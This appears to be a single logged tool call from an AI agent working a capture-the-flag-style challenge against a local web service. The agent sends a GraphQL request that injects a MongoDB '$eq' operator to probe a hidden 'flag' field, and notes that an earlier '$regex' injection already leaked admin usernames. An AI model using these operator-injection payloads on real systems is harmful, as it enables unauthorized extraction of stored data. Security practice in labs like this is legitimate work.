# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: username regex对照已命中，regex通道有效；改用单请求探flag字段类型

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 若命中admin2则flag为布尔true，继续$eq变体；未命中则试$eq:1/$type","directly_call_identifier":"flag_type_eq_true_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query { users(search: \"{\\\\\\\"flag\\\\\\\": {\\\\\\\"$eq\\\\\\\": true}}\", options: \"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 10}\") { username email } }\"}","content-type":"application/json","https":"auto","method":"POST","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"human_readable_thought":"username regex对照已命中，regex通道有效；改用单请求探flag字段类型","next_movements":[{"content":"username $regex ^a 已命中 admin/admin2（regex通道对字符串字段有效），继续以单请求探测 flag 字段类型：$eq true / $eq 1 / $type","id":"probe_domain_endpoint","op":"doing"},{"content":"已用与 is_admin 注入相同的转义格式完成 username $regex ^a 对照请求并命中，TODO 关闭","id":"regex_control_fixed","op":"done"}],"server_name":""}
```

